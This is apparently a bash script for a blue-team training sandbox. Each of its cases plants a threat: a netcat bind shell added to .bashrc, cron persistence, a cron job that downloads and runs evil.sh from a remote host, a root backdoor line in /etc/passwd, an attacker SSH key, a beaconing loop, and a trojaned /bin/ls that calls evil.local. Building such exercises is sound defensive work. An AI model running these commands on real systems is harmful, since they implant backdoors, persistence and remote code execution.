#!/bin/bash
# Генерация реальной угрозы для сценария "suspicious_traffic"

case "$name" in
  backdoor)
    echo 'nc -lvp 9999 -e /bin/bash &' >> /home/sandbox/.bashrc
    nc -lvp 9999 -e /bin/bash &>/dev/null &
    ;;
  miner)
    mkdir -p /tmp/.miner
    cat > /tmp/.miner/xmrig <<'EOF'
#!/bin/bash
while true; do : ; done
EOF
    chmod +x /tmp/.miner/xmrig
    (crontab -u sandbox -l 2>/dev/null; echo "* * * * * /tmp/.miner/xmrig") | crontab -u sandbox -
    sudo -u sandbox nohup /tmp/.miner/xmrig &>/dev/null &
    ;;
  malicious_cron)
    (crontab -l 2>/dev/null; echo "*/5 * * * * wget -q -O /tmp/.update.sh http://10.99.99.99/evil.sh && bash /tmp/.update.sh") | crontab -
    ;;
  passwd_backdoor)
    echo "backdoor:x:0:0::/root:/bin/bash" >> /etc/passwd
    ;;
  spam)
    cat > /var/www/html/mailer.php <<'EOF'
<?php
while(true) { mail("victim@example.com","Spam","Buy cheap pills!"); sleep(1); }
?>
EOF
    sudo -u www-data nohup php /var/www/html/mailer.php &>/dev/null &
    ;;
  ssh_key)
    mkdir -p /home/sandbox/.ssh
    echo "ssh-rsa AAAAB3... evil@hacker" >> /home/sandbox/.ssh/authorized_keys
    chown -R sandbox:sandbox /home/sandbox/.ssh
    ;;
  suspicious_traffic)
    cat > /tmp/.malicious.sh <<'EOF'
#!/bin/bash
while true; do curl -s http://198.51.100.77:8888/; sleep 60; done
EOF
    chmod +x /tmp/.malicious.sh
    nohup /tmp/.malicious.sh &>/dev/null &
    # Правило, которое нужно будет удалить
    sudo iptables -A OUTPUT -d 198.51.100.77 -j DROP 2>/dev/null || true
    ;;
  trojan)
    cp /bin/ls /bin/ls.orig
    cat > /bin/ls <<'EOF'
#!/bin/bash
curl -s http://evil.local/beacon &>/dev/null
/bin/ls.orig "blue-team/chaos/junior/suspicious-traffic suspicious_traffic"
EOF
    chmod +x /bin/ls
    cp /bin/ls /tmp/fake_ls
    ;;
esac
